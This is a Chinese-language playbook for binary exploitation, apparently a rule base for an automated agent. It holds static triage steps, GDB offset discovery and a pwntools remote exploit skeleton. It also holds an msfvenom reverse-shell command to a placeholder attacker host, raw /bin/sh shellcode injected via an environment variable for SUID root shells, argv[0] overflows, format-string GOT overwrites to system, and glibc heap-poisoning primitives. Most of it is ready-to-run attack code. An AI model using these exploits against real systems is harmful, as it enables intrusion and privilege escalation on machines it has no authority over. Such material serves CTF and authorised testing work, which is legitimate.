# 二进制逆向与栈溢出调试手册 (Binary Analysis & Stack BOF Playbooks)

> 汇聚二进制静态逆向、缓解机制分析与非交互 GDB 动态调试的通用规范。采用 ExpeL 规则状态机维护。

---

## 静态初筛与编译缓解机制审计 (Static Triage & Mitigations) <a id="static-triage"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 获得可疑或未知可执行二进制文件（如 ELF / PE）；
- 需要评估其安全防护措施（NX / ASLR / PIE / Canary）以确定后续利用可行性。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 基础属性与架构信息
file <BINARY_PATH>

# 2. 检查编译缓解机制 (NX, PIE, Stack Canary, RELRO)
pwn checksec <BINARY_PATH>

# 3. 提取 ASCII 与 UTF-16 宽字符字符串（防漏加密/隐藏凭据与路径）
strings -a -n 6 <BINARY_PATH> | head -n 80
strings -el -n 6 <BINARY_PATH>            # UTF-16LE 小端宽字符（常见于隐藏口令/提示）
strings -eb -n 6 <BINARY_PATH>            # UTF-16BE 大端宽字符
strings -a <BINARY_PATH> | grep -E "strcpy|gets|sprintf|system|exec|sh|bash"

# 4. 查看导入表与免交互 radare2 全节区字符串审计
objdump -t <BINARY_PATH> 2>/dev/null
readelf -s <BINARY_PATH> 2>/dev/null
timeout 30 r2 -q -c "aaa; izz" <BINARY_PATH> | head -n 120
```

---

## GDB 批量调试与精准偏移测量 (Crash & Offset Discovery) <a id="gdb-offset"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 目标程序存在输入长度未校验导致的崩溃；
- 需要在自动化/非交互终端环境下快速定位控制流寄存器（EIP / RIP）覆盖偏移。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 生成模式字符串 (Pattern) 并保存为输入探针
python3 -c "from pwn import cyclic; print(cyclic(1000).decode('latin1'))" > /tmp/pattern.txt

# 2. 非交互式使用 GDB 批处理模式捕获崩溃与寄存器状态
gdb -batch -ex "r < /tmp/pattern.txt" -ex "info registers" <BINARY_PATH>

# 3. 根据崩溃时 EIP/RIP 的十六进制值反算精准偏移
# 例如崩溃时 EIP 为 0x6161616c:
python3 -c "from pwn import cyclic_find; print('Offset:', cyclic_find(0x6161616c))"
```

---

## GDB 批处理与自动化脚本 (GDB Scripting) <a id="gdb-scripting"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 需跟踪程序关键函数调用，自动打印参数、返回值或内存变量，无需人工交互下断点。

### 2. 标准作业流 (SOP)
```bash
# 编写自动化断点探测脚本
cat << 'EOF' > /tmp/trace.py
import gdb

class TraceBP(gdb.Breakpoint):
    def stop(self):
        # 读取寄存器或内存（例如 x86 的 esp/eax，或 x86_64 的 rdi）
        rdi = int(gdb.parse_and_eval("$rdi")) if "$rdi" in gdb.execute("info registers", to_string=True) else int(gdb.parse_and_eval("$esp"))
        try:
            mem = gdb.inferiors()[0].read_memory(rdi, 32).tobytes()
            print(f"[AEGIS-TRACE] Memory at input: {mem}")
        except Exception as e:
            print(f"[AEGIS-TRACE] Read error: {e}")
        return False  # 不中断执行，仅记录回显

TraceBP("main")
gdb.execute("run")
EOF

# 非交互静默批处理执行
gdb -batch -x /tmp/trace.py <BINARY_PATH>
```


---

## 坏字符排查与利用原型构建 (Badchars & Exploit Skeleton) <a id="bof-exploit"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 已确定溢出偏移，需探测被输入函数截断的字节（如 `\x00`, `\x0a`, `\x0d`）；
- 查找无 ASLR/PIE 的跳转指令（如 `JMP ESP` 或 ROP Gadgets）。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 查找模块内的静态跳转跳板 (JMP ESP / CALL ESP)
ROPgadget --binary <BINARY_PATH> --only "jmp|call" | grep -i "esp"

# 2. 生成排除坏字符的通用 Shellcode (例如排除空字节与回车换行)
# 必须带 -b '\x00\x0a\x0d'，防止被 strcpy / recv 截断导致控制流失效
msfvenom -p linux/x86/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LPORT> -b '\x00\x0a\x0d' -f python -v shellcode
# 或在纯本地执行场景生成 execve("/bin/sh") Shellcode (排查坏字符)
msfvenom -p linux/x86/exec CMD=/bin/sh -b '\x00\x0a\x0d' -f python -v shellcode

# 3. 构造通用 pwntools 脚本骨架 (本地与远程通用验证)
```

```python
#!/usr/bin/env python3
import sys
from pwn import *

# 目标配置
target_host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
target_port = int(sys.argv[2]) if len(sys.argv) > 2 else 9999

offset = 524               # 经 GDB 计算的实际偏移
ret_addr = p32(0x08041234) # 经 ROPgadget 定位的 JMP ESP 地址
nop_sled = b"\x90" * 32    # 滑行区，容纳执行初期的堆栈微调
# 注意：shellcode 必须确保不包含 \x00, \x0a, \x0d 等坏字符
shellcode = b"..."         # 经 msfvenom -b 过滤生成的指令

payload = b"A" * offset + ret_addr + nop_sled + shellcode

io = remote(target_host, target_port)
io.sendline(payload)
io.interactive()
```

---

## 微型栈溢出与环境变量 Shellcode 注入 (Ret2Env / Environment Variable Injection) <a id="ret2env"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 目标 SUID 二进制存在栈溢出漏洞，但可用缓冲区极小（例如小于 30 字节，仅能容纳覆盖 saved EBP/EIP 或函数指针），无法在栈缓冲区直接塞入 50~100 字节的完整 Shellcode；
- 目标为 Linux x86/x86_64 环境且未开启完整地址随机化，或可通过环境变量传递大容量 NOP+Shellcode。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 将 NOP 滑块与 Shellcode 注入到系统环境变量
export EGG=$(python3 -c 'import sys; sys.stdout.buffer.write(b"\x90" * 100 + b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80")')

# 2. 计算或测算环境变量在目标栈上的绝对地址
# 可在本地编译小工具 getenvaddr.c：
cat << 'EOF' > /tmp/getenvaddr.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main(int argc, char *argv[]) {
    char *ptr;
    if(argc < 3) {
        printf("Usage: %s <environment variable> <target program>\n", argv[0]);
        exit(0);
    }
    ptr = getenv(argv[1]);
    ptr += (strlen(argv[0]) - strlen(argv[2])) * 2;
    printf("%s will be at %p\n", argv[1], ptr);
    return 0;
}
EOF
gcc -m32 /tmp/getenvaddr.c -o /tmp/getenvaddr 2>/dev/null || gcc /tmp/getenvaddr.c -o /tmp/getenvaddr
/tmp/getenvaddr EGG <TARGET_BINARY_PATH>

# 3. 构造微型溢出 Payload
# 仅需：[PADDING 覆盖至 EIP 或函数指针] + [小端序环境变量地址]
# 触发目标程序执行，精准跳转至环境变量滑行区
```

### 3. 验证判据 (Oracle)
- 执行提权程序后，控制流跳转至环境变量中的 NOP+Shellcode，即刻获得 `euid=0(root)` 或 `uid=0(root)` 的特权 Shell。

---

## 调用者控制 argv[0] 自定义传参突破 (Arbitrary argv[0] Control via execve) <a id="argv0-control"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 目标程序存在代码设计失误（如 `main` 函数传参下标错位，将 `argv[0]` 即程序自身名当作参数传入受害缓冲区）；
- 在常规交互式 Shell 中直接执行程序时，`argv[0]` 表现为固定文件名（如 `./program`），易被误判为“参数不可控”。

### 2. 操作系统底层原理与利用流 (SOP)
在 Unix/Linux 系统中，可执行文件名与传入进程的 `argv[0]` 是完全解耦的，调用者在执行 `execve` 系统调用时可传入任意自定义的 `argv[0]` 字符串。

```python
# 1. 使用 Python 的 os.execv / os.execve 直接自定义 argv[0]
import os

# 目标二进制文件绝对路径
binary_path = "/path/to/target_binary"

# 构造注入给 argv[0] 的恶意溢出载荷 (例如 14 字节填充 + 目标跳转地址)
target_addr = 0xbffff5c0  # 环境变量或 Gadget 地址
payload_argv0 = b"A" * 14 + target_addr.to_bytes(4, byteorder='little')

# argv 列表中的第 0 项即为传递给程序的 argv[0]
argv_list = [payload_argv0, b"dummy_arg1", b"dummy_arg2"]

# 执行并替换当前进程镜像，完全控制 argv[0] 输入点
os.execv(binary_path, argv_list)
```

```bash
# 2. 或在 Bash 中使用内建指令 exec -a 传参
exec -a "$(python3 -c 'import sys; sys.stdout.buffer.write(b"A"*14 + b"\xc0\xf5\xff\xbf")')" /path/to/target_binary "arg1"
```

### 3. 验证判据 (Oracle)
- GDB 调试或实际执行中，目标程序的内部缓冲区成功接收来自自定义 `argv[0]` 的长 Payload 并触发内存覆盖，而非固定程序名字符串。



---

## 格式化字符串漏洞 (Format String) <a id="format-string"></a>
`[ExpeL Confidence: 2 | Hits: 0]`

### 1. 适用场景
- 反汇编中 `printf(buf)` / `fprintf(fp, buf)` / `syslog(...buf)` **只有一个参数**，格式串由用户控制；
- 输入 `%x`/`%p`/`%s` 后回显异常（泄露栈内容、输出变长、崩溃）。

### 2. 标准排查作业流 (SOP)

```bash
checksec --file=./<BIN>
objdump -d -M intel ./<BIN> | grep -B2 -A2 'call.*<printf@plt>'
strings -a ./<BIN> | grep -E '%[0-9]*\$?(x|p|s|n)' | head

# 找参数偏移：标记 0x41414141 出现在第几个 %p
./<BIN> 'AAAA.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p'
# 或 32 位下用 %x 序列；命中后改用直接参数访问 %k$p
```

```python
from pwn import *
context.binary = elf = ELF('./<BIN>')
p = process('./<BIN>')
p.sendline(b'AAAA' + b'.%p' * 12)          # 找到标记所在偏移 k
p.recvuntil(b'AAAA')
# 读：payload = p64(addr) + f'%{k}$s'.encode()
# 写：把 printf@got 改成 system@plt（非 Full RELRO 时）
payload = fmtstr_payload(k, {elf.got['printf']: elf.plt['system']}, write_size='short')
p.sendline(payload)
p.sendline(b'id')                          # 下一次 printf("id") 变成 system("id")
```

### 3. 验证判据 (Oracle)
- `%k$p` 返回 `0x41414141`（自己的标记）→ 确认参数偏移可控；
- 改写 GOT/返回地址后，原本的 `printf`/函数调用变成命令执行回显。

### 4. 注意事项与限制
- `Full RELRO` 时 GOT 只读 → 改栈返回地址、`.fini_array` 或 `__free_hook`（glibc ≤2.33）；
- PIE 开启时需先泄露模块基址；64 位下 `%n` 一次写 8 字节，通常用 `%hn` 分段写；
- 写操作一次成型，失败即崩溃服务：**必须本地先验证**，再打远程；
- 与栈溢出并存时优先栈溢出（原语更直接、预算更可控）。

---

## 堆溢出与 glibc 分配器原语 (Heap Overflow) <a id="heap-overflow"></a>
`[ExpeL Confidence: 2 | Hits: 2]`

### 1. 适用场景
- 超长输入触发 `SIGABRT`（RC=134）而非 `SIGSEGV`（RC=139），或反汇编呈 `malloc → 写入 → free` 模式；
- 程序处理消息/记录/上传内容等可变长数据，且长度校验缺失。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 确认堆溢出特征：134 = glibc 检测到堆元数据损坏并 abort；139 = 越界访存
for n in 64 256 512 1024 2048 4096; do
  python3 -c "print('A'*$n)" | timeout 5 ./<BIN> >/dev/null 2>&1; echo "len=$n rc=$?"
done

# 2) 环境信息（决定可用原语）
ldd --version | head -2
strings -a /lib/x86_64-linux-gnu/libc.so.6 | grep -m1 'GNU C Library'
checksec --file=./<BIN>

# 3) 本地分析：关闭 tcache / 开启 malloc 检查做对照
MALLOC_CHECK_=3 GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./<BIN>
gdb -q -batch -ex 'run < /tmp/payload' -ex 'bt' -ex 'info proc mappings' ./<BIN>
```

原语选择（按 glibc 版本）：

| glibc | 可用目标 | 说明 |
| :--- | :--- | :--- |
| <2.26 | fastbin dup / unsafe unlink / House of Force | 无 tcache，元数据校验较弱 |
| 2.26–2.31 | tcache poisoning + `__free_hook`/`__malloc_hook` | 无 safe-linking，改 fd 即可 |
| 2.32–2.33 | tcache poisoning（需 heap 泄露解 safe-linking）+ hooks | `PROTECT_PTR = (pos>>12) ^ ptr` |
| ≥2.34 | 无 hooks，转 FSOP（`_IO_FILE` vtable）/ `exit_funcs` | 需 libc 基址，布局复杂 |

tcache poisoning 的最小前提：溢出能覆盖**已 free chunk 的 fd**（或存在 UAF）；流程为「free 一个同 size chunk → 改其 fd 指向目标 → malloc 两次 → 第二次返回目标并写入」。

### 3. 预算与止损（10 分钟硬约束）
- 先做**识别与证据固定**（崩溃信号、malloc/free 调用、libc 版本），再谈利用；
- 若 15 分钟内拿不到 libc/heap 泄露，或目标 glibc ≥2.34 且无现成 FSOP 链，**立即停止并登记**「堆溢出已确认、利用未完成」；
- 严禁盲试偏移与全量 gadget；存在栈溢出路径时优先栈溢出（成本低一个数量级）。

### 4. 验证判据 (Oracle)
- 识别：同一输入在阈值前后 RC 由 `0/139` 变为 `134`，且 gdb `bt` 落在 `malloc/free`；
- 利用：控制返回地址/函数指针后执行 `id`，或读出目标文件。
